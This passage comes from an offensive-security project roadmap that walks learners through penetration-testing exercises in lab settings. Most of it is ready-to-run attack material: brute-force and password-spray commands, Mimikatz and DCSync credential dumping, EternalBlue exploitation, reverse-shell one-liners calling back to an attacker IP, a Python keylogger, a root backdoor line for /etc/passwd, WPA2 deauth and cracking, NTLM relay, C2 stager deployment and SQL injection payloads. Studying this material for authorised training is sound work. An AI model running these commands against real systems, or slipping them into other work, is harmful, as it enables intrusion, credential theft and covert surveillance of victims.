  ssh://192.168.1.10 -t 4 -V

# With username list
hydra -L /usr/share/seclists/Usernames/top-usernames-shortlist.txt \
  -P /usr/share/wordlists/rockyou.txt \
  ssh://192.168.1.10

# Medusa SSH brute force
medusa -h 192.168.1.10 -u admin -P /usr/share/wordlists/rockyou.txt -M ssh

# HTTP form brute force
hydra -l admin -P /usr/share/wordlists/rockyou.txt \
  http-post-form "192.168.1.10/login.php:username=^USER^&password=^PASS^:Invalid"
```

---

#### Project 18: Custom Wordlist Generation

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 3–4 Days |
| 🗂️ **Category** | Password Attacks |
| 🔧 **Tools** | CeWL · crunch · CUPP |

**Description:** Generate targeted custom wordlists based on a target's website content and known personal information for more effective brute force attacks.

**💻 How to Start:**
```bash
# CeWL — scrape website words for custom wordlist
cewl http://target.com -m 6 -d 2 -w wordlist.txt
# -m 6 = minimum word length 6, -d 2 = crawl depth 2

# Crunch — pattern-based wordlist
crunch 8 8 -t Admin@@@ -o admin_words.txt

# Date-based passwords
crunch 8 8 12345678 -o numbers.txt

# CUPP — profile-based personal password generator
pip3 install cupp
cupp -i   # Interactive mode

# Combine wordlists
cat wordlist1.txt wordlist2.txt | sort -u > combined.txt
```

---

#### Project 19: Windows Password Dumping with Mimikatz

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 1 Week |
| 🗂️ **Category** | Credential Harvesting |
| 🔧 **Tools** | Mimikatz · Meterpreter |

**Description:** Use Mimikatz to dump plaintext passwords, NTLM hashes, and Kerberos tickets from Windows memory.

**💻 How to Start:**
```bash
# Via Meterpreter (after exploitation)
meterpreter > load kiwi
meterpreter > creds_all
meterpreter > lsa_dump_sam
meterpreter > lsa_dump_secrets
```
```powershell
# Via Mimikatz directly on Windows target (lab — run as Administrator)
.\mimikatz.exe

# In Mimikatz prompt:
privilege::debug
sekurlsa::logonpasswords
lsadump::sam
lsadump::lsa /patch
```

**🖥️ Real Lab Targets:**
- 🟥 **HackTheBox:** `Jerry` · `Blue` · `Legacy` — all have credential dumping in the chain
- 💻 **VulnHub:** Metasploitable 3 (Windows version)

---

### 🔧 EXPLOITATION BASICS

---

#### Project 20: Metasploit Framework Mastery

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 2 Weeks |
| 🗂️ **Category** | Exploitation Framework |
| 🔧 **Tools** | Metasploit · msfconsole · msfvenom |

**Description:** Master the Metasploit Framework — modules, payloads, exploits, and post-exploitation — the most important tool in any penetration tester's arsenal.

**Roadmap:**
```
Week 1 — Core Framework
  ├── [01] Learn msfconsole navigation and module structure
  ├── [02] Practice searching and using exploit modules
  ├── [03] Understand payload types (staged vs stageless, shells vs Meterpreter)
  └── [04] Exploit Metasploitable 2 services

Week 2 — Meterpreter & Post-Exploitation
  ├── [05] Learn all core Meterpreter commands
  ├── [06] Practice file upload/download, screenshot, keylogging
  ├── [07] Use post-exploitation modules
  └── [08] Practice pivoting with Meterpreter routing
```

**💻 How to Start:**
```bash
# Launch Metasploit
msfconsole

# Search for exploit
search ms17-010

# Use an exploit module
use exploit/windows/smb/ms17_010_eternalblue

# Show required options
show options

# Set target and payload
set RHOSTS 192.168.1.10
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.1.5
set LPORT 4444

# Run
exploit

# Basic Meterpreter commands
sysinfo
getuid
hashdump
shell
upload /path/to/file C:\\Windows\\Temp\\file
download C:\\important.txt
run post/multi/recon/local_exploit_suggester
```

**🖥️ Real Lab Targets:**
- 💻 **VulnHub:** Metasploitable 2 — designed for Metasploit practice
- 🟦 **TryHackMe:** [Metasploit](https://tryhackme.com/room/metasploitintro)
- 🟥 **HackTheBox:** `Blue` (EternalBlue) · `Legacy` (MS08-067)

**✅ What You Gain:**
```
After this project you can:
  ✔  Use Metasploit confidently across all phases of a pentest
  ✔  Select and configure the right payload for any scenario
  ✔  Perform post-exploitation with full Meterpreter command set
  ✔  Pivot to additional network segments from a compromised host
  ✔  Pass OSCP-level Metasploit questions in certification exams
```

---

#### Project 21: Reverse Shell Techniques

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 3–4 Days |
| 🗂️ **Category** | Exploitation |
| 🔧 **Tools** | netcat · bash · Python · PHP |

**Description:** Create and catch reverse shells using multiple methods — understanding how shell callbacks work is fundamental to all offensive operations.

**💻 How to Start:**
```bash
# On your Kali (listener)
nc -lvnp 4444

# Bash reverse shell (run on target)
bash -i >& /dev/tcp/192.168.1.5/4444 0>&1

# Python reverse shell
python3 -c 'import socket,subprocess,os; s=socket.socket(); s.connect(("192.168.1.5",4444)); os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2); subprocess.call(["/bin/sh","-i"])'

# Netcat reverse shell
nc 192.168.1.5 4444 -e /bin/bash

# PHP reverse shell (web server with PHP)
php -r '$sock=fsockopen("192.168.1.5",4444); exec("/bin/sh -i <&3 >&3 2>&3");'

# Upgrade to fully interactive TTY
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Then: Ctrl+Z → stty raw -echo; fg → reset
```

---

#### Project 22: EternalBlue (MS17-010) Exploit Lab

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 1 Week |
| 🗂️ **Category** | Remote Code Execution |
| 🔧 **Tools** | Metasploit · Windows 7 VM |

**Description:** Exploit the infamous EternalBlue vulnerability on an unpatched Windows 7 VM — one of the most impactful exploits in history (WannaCry/NotPetya used it).

**💻 How to Start:**
```bash
msfconsole
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 192.168.1.10
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.1.5
set LPORT 4444
run

# After Meterpreter:
getuid         # Should show NT AUTHORITY\SYSTEM
getsystem
hashdump
run post/multi/recon/local_exploit_suggester

# Manual version (without Metasploit)
git clone https://github.com/worawit/MS17-010.git
cd MS17-010 && python3 checker.py 192.168.1.10
```

**🖥️ Real Lab Targets:**
- 🟥 **HackTheBox:** `Blue` machine (classic EternalBlue machine)
- 🟦 **TryHackMe:** [Blue](https://tryhackme.com/room/blue) room

---

#### Project 23: SMB Enumeration

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 3–4 Days |
| 🗂️ **Category** | Windows Enumeration |
| 🔧 **Tools** | enum4linux · smbclient · nmap |

**Description:** Enumerate Windows/Samba SMB shares, users, groups, and password policies without authentication.

**💻 How to Start:**
```bash
# Nmap SMB scripts
nmap --script smb-enum-shares,smb-enum-users,smb-os-discovery 192.168.1.10

# Enum4linux full enumeration
enum4linux -a 192.168.1.10

# List SMB shares
smbclient -L \\\\192.168.1.10\\ -N

# Connect to a share
smbclient \\\\192.168.1.10\\ShareName -N

# Get all files from share
smbclient \\\\192.168.1.10\\ShareName -N -c "prompt OFF; recurse ON; mget *"

# Check for null session
rpcclient -U "" -N 192.168.1.10
rpcclient> enumdomusers
rpcclient> enumdomgroups
```

---

#### Project 24: SMTP Enumeration & Email Spoofing

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 3–4 Days |
| 🗂️ **Category** | Email Security |
| 🔧 **Tools** | smtp-user-enum · swaks · nmap |

**Description:** Enumerate valid email users via SMTP commands and send spoofed emails in a lab environment — essential for social engineering campaigns.

**💻 How to Start:**
```bash
# Nmap SMTP enumeration
nmap --script smtp-enum-users --script-args smtp-enum-users.methods={VRFY,EXPN,RCPT} 192.168.1.10

# smtp-user-enum tool
smtp-user-enum -M VRFY -U /usr/share/seclists/Usernames/top-usernames-shortlist.txt -t 192.168.1.10

# Manual SMTP interaction
telnet 192.168.1.10 25
HELO attacker.com
VRFY root
EXPN admin

# Send spoofed test email with swaks (lab only)
swaks --to victim@lab.local --from ceo@lab.local \
  --server 192.168.1.10 \
  --body "Test phishing email" \
  --header "Subject: Urgent Action Required"
```

---

#### Project 25: SNMP Enumeration

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 3 Days |
| 🗂️ **Category** | Service Enumeration |
| 🔧 **Tools** | snmpwalk · onesixtyone · snmp-check |

**Description:** Enumerate SNMP-enabled network devices to extract system info, running processes, network interfaces, and installed software.

**💻 How to Start:**
```bash
# Install SNMP tools
sudo apt install snmp snmpwalk onesixtyone

# Scan for SNMP hosts
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt 192.168.1.0/24

# Walk SNMP tree (community string: public)
snmpwalk -v2c -c public 192.168.1.10

# Get specific info
snmpwalk -v2c -c public 192.168.1.10 1.3.6.1.2.1.1    # System info
snmpwalk -v2c -c public 192.168.1.10 1.3.6.1.2.1.25.4  # Running processes

# Use snmp-check tool
snmp-check 192.168.1.10 -c public -v 2c
```

---

#### Project 26: Python Keylogger

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 3–5 Days |
| 🗂️ **Category** | Malware Development Basics |
| 🔧 **Tools** | Python3 · pynput |

**Description:** Write a simple keylogger in Python to understand how malware captures keystrokes — run only on your own test machine.

**💻 How to Start:**
```python
# Install dependency
pip3 install pynput

# Create keylogger.py
from pynput.keyboard import Key, Listener
import logging

logging.basicConfig(filename="keylog.txt", level=logging.DEBUG, format='%(message)s')

def on_press(key):
    try:
        logging.info(f'{key.char}')
    except AttributeError:
        logging.info(f' [{key}] ')

def on_release(key):
    if key == Key.esc:
        return False

with Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()

# Run: python3 keylogger.py
# Output saved to keylog.txt
```

---

#### Project 27: Linux Privilege Escalation

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 2 Weeks |
| 🗂️ **Category** | Post-Exploitation |
| 🔧 **Tools** | linpeas · sudo · SUID binaries |

**Description:** After getting a low-privilege shell on a Linux target, escalate to root using SUID binaries, sudo misconfigurations, writable cron jobs, and kernel exploits.

**Roadmap:**
```
Week 1 — Enumeration & Common Vectors
  ├── [01] Run LinPEAS for automated enumeration
  ├── [02] Manually check sudo permissions (sudo -l)
  ├── [03] Find SUID binaries and reference GTFOBins
  └── [04] Check cron jobs for writable scripts

Week 2 — Advanced Techniques
  ├── [05] Exploit writable /etc/passwd
  ├── [06] Path hijacking via writable PATH directories
  ├── [07] Kernel exploit identification and exploitation
  └── [08] NFS shares and weak permissions
```

**💻 How to Start:**
```bash
# After getting low-priv shell on Linux target

# Download and run LinPEAS
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh

# Manual checks:
sudo -l                           # Check sudo permissions
find / -perm -4000 2>/dev/null   # Find SUID binaries
cat /etc/crontab                  # Cronjobs
ls -la /home/*                    # Readable home dirs

# SUID exploitation example (if /usr/bin/find has SUID)
find . -exec /bin/sh -p \; -quit

# Sudo exploit (if user can run vim as sudo)
sudo vim -c ':!/bin/bash'

# Writable /etc/passwd trick
echo 'hacker:$(openssl passwd hack123):0:0:root:/root:/bin/bash' >> /etc/passwd
```

**🖥️ Real Lab Targets:**
- 🟦 **TryHackMe:** [Linux PrivEsc](https://tryhackme.com/room/linuxprivesc)
- 🟥 **HackTheBox:** `Bashed` · `Nibbles` · `Shocker`

**✅ What You Gain:**
```
After this project you can:
  ✔  Systematically enumerate Linux systems for privilege escalation paths
  ✔  Exploit SUID binaries, sudo misconfigs, and writable cron jobs
  ✔  Use LinPEAS/LinEnum for rapid automated enumeration
  ✔  Achieve root on CTF machines and real engagements
  ✔  Reference GTFOBins to escalate from any binary
```

---

#### Project 28: Windows Privilege Escalation

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 2 Weeks |
| 🗂️ **Category** | Post-Exploitation |
| 🔧 **Tools** | winPEAS · PowerUp · Metasploit |

**Description:** Escalate from a low-privilege Windows shell to SYSTEM using unquoted service paths, weak permissions, token impersonation, and kernel exploits.

**💻 How to Start:**
```powershell
# Download WinPEAS on target
certutil -urlcache -f http://192.168.1.5:8000/winPEASx64.exe winpeas.exe
.\winpeas.exe

# Manual checks in PowerShell:
whoami /priv                  # Privileges
net user                      # Local users
net localgroup administrators # Admin group
systeminfo                    # OS version (for kernel exploits)

# Check for unquoted service paths
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows"

# PowerUp — automated PrivEsc checks
.\PowerUp.ps1
Invoke-AllChecks

# AlwaysInstallElevated check
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer
```

**🖥️ Real Lab Targets:**
- 🟦 **TryHackMe:** [Windows PrivEsc](https://tryhackme.com/room/windows10privesc)
- 🟥 **HackTheBox:** `Bounty` · `Silo` · `Jeeves`

---

#### Project 29: FTP & Anonymous Login Enumeration

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 2–3 Days |
| 🗂️ **Category** | Service Exploitation |
| 🔧 **Tools** | nmap · ftp · Metasploit |

**💻 How to Start:**
```bash
# Check for anonymous FTP
nmap --script ftp-anon 192.168.1.10

# Manual FTP connection
ftp 192.168.1.10
# Username: anonymous
# Password: (blank or any email)

# List files, download, upload
ls -la
get secret_file.txt
put exploit.php

# Metasploit FTP scanner
msfconsole
use auxiliary/scanner/ftp/anonymous
set RHOSTS 192.168.1.10
run
```

---

#### Project 30: Network Credential Sniffing

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 3 Days |
| 🗂️ **Category** | Credential Capture |
| 🔧 **Tools** | Wireshark · tcpdump · dsniff |

**Description:** Intercept and extract credentials transmitted over unencrypted protocols (HTTP, FTP, Telnet) on a lab network.

**💻 How to Start:**
```bash
# Install dsniff
sudo apt install dsniff

# Capture credentials from all unencrypted protocols
sudo dsniff -i eth0

# urlsnarf — capture URLs
sudo urlsnarf -i eth0

# tcpdump capture FTP credentials
sudo tcpdump -i eth0 port 21 -A | grep -iE "user|pass"

# Wireshark filters for credentials
# FTP: ftp.request.command == "USER" || ftp.request.command == "PASS"
# HTTP POST: http.request.method == "POST"
```

---

#### Project 31: Buffer Overflow Attack (Linux x86)

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner→Intermediate |
| ⏱️ **Time** | 2 Weeks |
| 🗂️ **Category** | Binary Exploitation |
| 🔧 **Tools** | gdb · pwndbg · Python · pwntools |

**Description:** Exploit a classic stack-based buffer overflow on a vulnerable Linux binary — the foundation of all binary exploitation skills.

**Roadmap:**
```
Week 1 — Theory & Setup
  ├── [01] Learn stack memory layout (stack, heap, code, data)
  ├── [02] Understand EIP overwrite concept
  ├── [03] Install pwndbg on GDB
  └── [04] Compile a vulnerable C binary to practice on

Week 2 — Exploitation
  ├── [05] Find the overflow offset with cyclic pattern
  ├── [06] Control EIP and redirect execution
  ├── [07] Find bad chars and write shellcode
  └── [08] Complete a full working exploit
```

**💻 How to Start:**
```bash
# Install tools
sudo apt install gdb python3-pwntools

# Create vulnerable C program (lab target)
cat > vuln.c << EOF
#include <string.h>
#include <stdio.h>
void vuln(char *str) {
    char buffer[64];
    strcpy(buffer, str);
}
int main(int argc, char *argv[]) {
    vuln(argv[1]);
    printf("No overflow\n");
    return 0;
}
EOF

gcc -m32 -fno-stack-protector -z execstack -o vuln vuln.c

# Analyze with GDB
gdb ./vuln
(gdb) run $(python3 -c "print('A'*100)")
(gdb) info registers

# Find EIP offset
msf-pattern_create -l 200
# Run with pattern, note EIP value
msf-pattern_offset -q [EIP_value]
```

**🖥️ Real Lab Targets:**
- 🟦 **TryHackMe:** [Buffer Overflow Prep](https://tryhackme.com/room/bufferoverflowprep)
- 🟥 **HackTheBox:** `Brainfuck` · `October` · any machine with a custom binary

---

#### Project 32: WiFi WPA2 Password Cracking

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 1 Week |
| 🗂️ **Category** | Wireless Security |
| 🔧 **Tools** | aircrack-ng · hashcat · wireless adapter |

> ⚠️ Only on your own WiFi networks in a controlled lab setting

**💻 How to Start:**
```bash
# Check wireless interface
iwconfig

# Enable monitor mode
sudo airmon-ng start wlan0

# Scan for networks
sudo airodump-ng wlan0mon

# Capture handshake from target network
sudo airodump-ng -c [channel] --bssid [AP_MAC] -w capture wlan0mon

# Deauth a client to force re-authentication
sudo aireplay-ng -0 5 -a [AP_MAC] -c [CLIENT_MAC] wlan0mon

# Crack the WPA2 handshake
aircrack-ng capture-01.cap -w /usr/share/wordlists/rockyou.txt

# Faster cracking with Hashcat (GPU)
cap2hccapx.bin capture-01.cap capture.hccapx
hashcat -m 2500 capture.hccapx /usr/share/wordlists/rockyou.txt
```

---

#### Project 33: Password Spray Against Active Directory

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 1 Week |
| 🗂️ **Category** | Active Directory Attacks |
| 🔧 **Tools** | crackmapexec · kerbrute |

**Description:** Spray one password across many AD accounts — the stealthy alternative to brute forcing that avoids account lockouts.

**💻 How to Start:**
```bash
# Install CrackMapExec
sudo apt install crackmapexec

# Enumerate domain users first
crackmapexec smb 192.168.1.10 -u '' -p '' --users

# Password spray (1 password, many users)
crackmapexec smb 192.168.1.0/24 -u users.txt -p 'Winter2024!' --continue-on-success

# Kerbrute for Kerberos-based spray
./kerbrute passwordspray --dc 192.168.1.10 -d lab.local users.txt 'Password123'

# Look for [+] in output for successful logins
```

---

#### Project 34: OSCP-Style Pentest Report Writing

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 3–5 Days |
| 🗂️ **Category** | Professional Skills |
| 🔧 **Tools** | Markdown · Pandoc · CherryTree · Flameshot |

**Description:** Learn to write professional penetration test reports — the deliverable clients actually pay for.

**💻 How to Start:**
```bash
# Download OSCP-style report template
git clone https://github.com/noraj/OSCP-Exam-Report-Template-Markdown

# Report structure:
# 1. Executive Summary
# 2. Methodology
# 3. Findings
#    - Finding Title
#    - Severity: Critical/High/Medium/Low
#    - Description
#    - Evidence (screenshots)
#    - Impact
#    - Remediation
# 4. Appendix

# Generate PDF from Markdown
sudo apt install pandoc texlive-full
pandoc report.md -o report.pdf

# Note-taking during assessments: CherryTree
sudo apt install cherrytree

# Screenshots: Flameshot
sudo apt install flameshot && flameshot gui
```

---

#### Project 35: Build a Recon Automation Framework

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟢 Beginner |
| ⏱️ **Time** | 2 Weeks |
| 🗂️ **Category** | OSINT / Tool Development |
| 🔧 **Tools** | Python · Nmap · theHarvester · Shodan |

**Description:** Chain all your recon tools together into an automated framework: run passive OSINT → port scan → web enum → generate report with a single command.

**Roadmap:**
```
Week 1 — Tool Integration
  ├── [01] Python wrapper for theHarvester
  ├── [02] Python-nmap integration for automated scanning
  ├── [03] Shodan API integration
  └── [04] DNS enumeration module

Week 2 — Automation & Reporting
  ├── [05] Pipeline orchestration (run all modules in sequence)
  ├── [06] JSON data structure to store all findings
  ├── [07] HTML/Markdown report generator
  └── [08] CLI interface with argparse
```

**💻 How to Start:**
```python
import subprocess
import json
import nmap

def run_recon(target):
    results = {"target": target, "passive": {}, "active": {}}

    # theHarvester
    harvest = subprocess.run(
        ["theHarvester", "-d", target, "-b", "google,shodan"],
        capture_output=True, text=True
    )
    results["passive"]["harvester"] = harvest.stdout

    # Nmap scan
    nm = nmap.PortScanner()
    nm.scan(target, arguments="-sV -sC -p 1-1000")
    results["active"]["nmap"] = nm[target].all_protocols()

    with open(f"recon_{target}.json", "w") as f:
        json.dump(results, f, indent=2)

    return results
```

---

## 🟡 Intermediate Projects (36–70)

> **Goal:** Master exploitation, web app attacks, Active Directory, and post-exploitation.
> **Prerequisites:** Complete all Beginner projects. Set up an AD home lab (Windows Server VM recommended).

---

### ⚔️ EXPLOITATION

---

#### Project 36: Kerberoasting

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟡 Intermediate |
| ⏱️ **Time** | 1 Week |
| 🗂️ **Category** | Active Directory |
| 🔧 **Tools** | Impacket · Rubeus · Hashcat |

**Description:** Request Kerberos service tickets for accounts with SPNs and crack them offline — one of the most common AD attack techniques used in real engagements.

**Roadmap:**
```
Day 1–2: Understand Kerberos authentication flow and TGS tickets
Day 3:   Use Impacket GetUserSPNs to identify kerberoastable accounts
Day 4:   Request and save TGS-REP hashes
Day 5:   Crack hashes with Hashcat mode 13100
Day 6:   Study mitigation: managed service accounts, strong passwords
Day 7:   Document findings in a professional pentest report format
```

**💻 How to Start:**
```bash
# Install Impacket
pip3 install impacket

# Request service tickets for SPNs
python3 /usr/share/doc/python3-impacket/examples/GetUserSPNs.py \
  lab.local/username:password \
  -dc-ip 192.168.1.10 \
  -request -outputfile kerberoast_hashes.txt

# Crack TGS tickets with Hashcat (mode 13100)
hashcat -m 13100 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt

# Using Rubeus (on Windows target)
.\Rubeus.exe kerberoast /outfile:hashes.txt /rc4opsec
```

**🖥️ Real Lab Targets:**
- 🟥 **HackTheBox:** `Active` machine (iconic Kerberoasting box)
- 🟦 **TryHackMe:** [Attacking Kerberos](https://tryhackme.com/room/attackingkerberos)

**✅ What You Gain:**
```
After this project you can:
  ✔  Identify and exploit Kerberoastable service accounts in any AD env
  ✔  Crack Kerberos TGS tickets offline with Hashcat
  ✔  Explain the attack at protocol level in interviews
  ✔  Chain Kerberoasting into lateral movement and domain takeover
```

---

#### Project 37: Pass-the-Hash Attack

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟡 Intermediate |
| ⏱️ **Time** | 1 Week |
| 🗂️ **Category** | Active Directory / Lateral Movement |
| 🔧 **Tools** | crackmapexec · Impacket · pth-winexe |

**Description:** Use captured NTLM hashes to authenticate to Windows systems without knowing the plaintext password — authenticate as any user across the network.

**💻 How to Start:**
```bash
# After dumping NTLM hashes (e.g., from hashdump or Mimikatz)

# Pass-the-hash with CrackMapExec
crackmapexec smb 192.168.1.10 -u Administrator \
  -H "aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0"

# Impacket psexec with hash
python3 psexec.py -hashes ":NTLM_HASH" Administrator@192.168.1.10

# Impacket wmiexec with hash (stealthier)
python3 wmiexec.py -hashes ":NTLM_HASH" Administrator@192.168.1.10

# Spray hash across entire subnet
crackmapexec smb 192.168.1.0/24 -u Administrator -H "NTLM_HASH" --local-auth
```

---

#### Project 38: BloodHound AD Attack Path Analysis

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟡 Intermediate |
| ⏱️ **Time** | 1–2 Weeks |
| 🗂️ **Category** | Active Directory |
| 🔧 **Tools** | BloodHound · SharpHound · Neo4j |

**Description:** Use BloodHound to map attack paths from any compromised account to Domain Admin — the most powerful AD reconnaissance tool available.

**Roadmap:**
```
Day 1–2: Set up Neo4j and BloodHound GUI
Day 3:   Collect AD data with SharpHound or bloodhound-python
Day 4:   Import data and run pre-built AD attack queries
Day 5:   Identify shortest path to Domain Admin
Day 6:   Identify Kerberoastable, AS-REP roastable, DCSync rights accounts
Day 7:   Build a custom attack path from your starting foothold
```

**💻 How to Start:**
```bash
# Setup Neo4j (BloodHound backend)
sudo apt install neo4j
sudo neo4j console
# Default password: neo4j → change on first login

# Download and run BloodHound
sudo apt install bloodhound
bloodhound

# Collect AD data with bloodhound-python from Kali
pip3 install bloodhound
bloodhound-python -u username -p password -d lab.local -ns 192.168.1.10 -c all

# Collect on Windows target with SharpHound
.\SharpHound.exe -c All

# Import zip file into BloodHound GUI
# Useful queries:
# "Find Shortest Path to Domain Admin"
# "Principals with DCSync Rights"
# "Kerberoastable Accounts"
# "Find all Domain Admins"
```

---

#### Project 39: DCSync Attack

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟡 Intermediate |
| ⏱️ **Time** | 1 Week |
| 🗂️ **Category** | Active Directory / Domain Dominance |
| 🔧 **Tools** | Impacket secretsdump · Mimikatz |

**Description:** Impersonate a Domain Controller to replicate password data — dump all domain account hashes as if you were the DC itself.

**💻 How to Start:**
```bash
# Prerequisites: Account with Replicating Directory Changes rights

# DCSync with Impacket secretsdump
python3 secretsdump.py lab.local/user:password@192.168.1.10

# Get all domain hashes
python3 secretsdump.py -just-dc-ntlm lab.local/user:password@192.168.1.10

# DCSync with Mimikatz (from Windows)
lsadump::dcsync /domain:lab.local /user:Administrator
lsadump::dcsync /domain:lab.local /all /csv

# After getting domain admin NTLM hash — pass the hash
python3 psexec.py -hashes ":NTLM_HASH" Administrator@192.168.1.10
```

---

#### Project 40: NTLM Relay Attack

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟡 Intermediate |
| ⏱️ **Time** | 1 Week |
| 🗂️ **Category** | Active Directory / Network Attacks |
| 🔧 **Tools** | Responder · ntlmrelayx |

**Description:** Capture NTLM authentication attempts and relay them to other machines — achieve code execution without ever cracking a hash.

**💻 How to Start:**
```bash
# Setup Responder to capture NTLM hashes
sudo responder -I eth0 -rdwv

# Simultaneously run ntlmrelayx to relay to target
python3 ntlmrelayx.py -t smb://192.168.1.10 -smb2support

# Relay to execute commands
python3 ntlmrelayx.py -t smb://192.168.1.10 -smb2support \
  -c "whoami > c:\users\public\pwned.txt"

# Force authentication from a victim (via UNC path in phishing)
# \\attacker-ip\share → triggers NTLM auth → Responder captures it

# If SMB signing disabled, relay for interactive shell:
python3 ntlmrelayx.py -t smb://192.168.1.10 -smb2support -i
nc 127.0.0.1 11000
```

---

#### Project 41: Pivoting with SSH & Proxychains

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟡 Intermediate |
| ⏱️ **Time** | 1 Week |
| 🗂️ **Category** | Post-Exploitation / Network Pivoting |
| 🔧 **Tools** | ssh · proxychains · metasploit |

**Description:** After compromising a host with multiple network interfaces, pivot to internal network segments that are otherwise unreachable.

**💻 How to Start:**
```bash
# After compromising a host with 2 network interfaces

# SSH Local Port Forward
ssh -L 8080:192.168.2.10:80 user@192.168.1.10
# Access internal web server via localhost:8080

# SSH Dynamic Port Forward (SOCKS proxy)
ssh -D 1080 user@192.168.1.10

# Configure proxychains
echo "socks5 127.0.0.1 1080" >> /etc/proxychains.conf

# Run tools through tunnel
proxychains nmap -sT 192.168.2.0/24
proxychains curl http://192.168.2.10

# Metasploit route pivoting
meterpreter > run post/multi/manage/autoroute SUBNET=192.168.2.0 NETMASK=/24
msf> use auxiliary/scanner/portscan/tcp
set RHOSTS 192.168.2.0/24
run
```

---

#### Project 42: PowerShell Empire / Covenant C2 Lab

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟡 Intermediate |
| ⏱️ **Time** | 2 Weeks |
| 🗂️ **Category** | Command & Control |
| 🔧 **Tools** | Covenant C2 · PowerShell Empire |

**Description:** Deploy and operate a real Command & Control framework — establish persistence, execute tasks, and manage multiple compromised hosts from a single operator interface.

**Roadmap:**
```
Week 1 — Setup & Deploy
  ├── [01] Install Covenant C2 or PowerShell Empire
  ├── [02] Set up HTTPS listener with valid certificate
  ├── [03] Generate stager payload for Windows target
  └── [04] Deploy agent on Windows VM and establish callback

Week 2 — Operator Skills
  ├── [05] Task agents: file upload/download, screenshot, keylogging
  ├── [06] Run .NET assemblies in memory (SharpHound, Rubeus)
  ├── [07] Lateral movement via agent (pass-the-hash, WMI)
  └── [08] Establish persistence (scheduled task, registry)
```

**💻 How to Start:**
```bash
# Install Covenant C2
git clone --recurse-submodules https://github.com/cobbr/Covenant
cd Covenant/Covenant && dotnet run
# Access web UI: https://127.0.0.1:7443

# OR use PowerShell Empire
sudo apt install powershell-empire
sudo powershell-empire server &
sudo powershell-empire client

# In Empire client:
uselistener http
set Host http://192.168.1.5
execute

usestager windows/launcher_bat
set Listener http
execute
# Run generated .bat on target
```

---

#### Project 43: Manual SQL Injection (No Tools)

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟡 Intermediate |
| ⏱️ **Time** | 1 Week |
| 🗂️ **Category** | Web App Security |
| 🔧 **Tools** | Browser · Burp Suite |

**Description:** Exploit SQL injection entirely by hand — UNION-based, blind boolean, and time-based — without relying on sqlmap.

**💻 How to Start:**
```
# Setup DVWA at security level: Medium or Low

# Boolean-based blind SQLi
' OR '1'='1
' OR 1=1 -- -

# UNION-based (find number of columns)
' UNION SELECT NULL -- 
' UNION SELECT NULL, NULL -- 

# Extract database version
' UNION SELECT @@version, NULL -- 

# Extract table names
' UNION SELECT table_name, NULL FROM information_schema.tables -- 

# Use Burp Suite Repeater to test payloads quickly
```

---

#### Project 44: Burp Suite Web App Penetration Testing

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟡 Intermediate |
| ⏱️ **Time** | 2 Weeks |
| 🗂️ **Category** | Web App Security |
| 🔧 **Tools** | Burp Suite Community/Pro |

**Description:** Master Burp Suite — the industry-standard web app testing tool. Learn proxy interception, Repeater, Intruder, Scanner, and the extension ecosystem.

**💻 How to Start:**
```
1. Open Burp Suite → Proxy → Options → set to 127.0.0.1:8080
2. Configure browser proxy to 127.0.0.1:8080
3. Navigate to DVWA → Intercept ON

# Key Burp features to master:
- Intercept & modify HTTP requests in transit
- Repeater: manually tweak and resend requests
- Intruder: automated fuzzing / brute force login forms
- Scanner (Pro): automated vulnerability detection
- Decoder: encode/decode Base64, URL, HTML
- Comparer: diff two responses

# Brute force with Intruder:
# Intercept login → Send to Intruder
# Mark username/password as §payload§
# Set payload list (wordlist)
# Attack type: Cluster Bomb
```

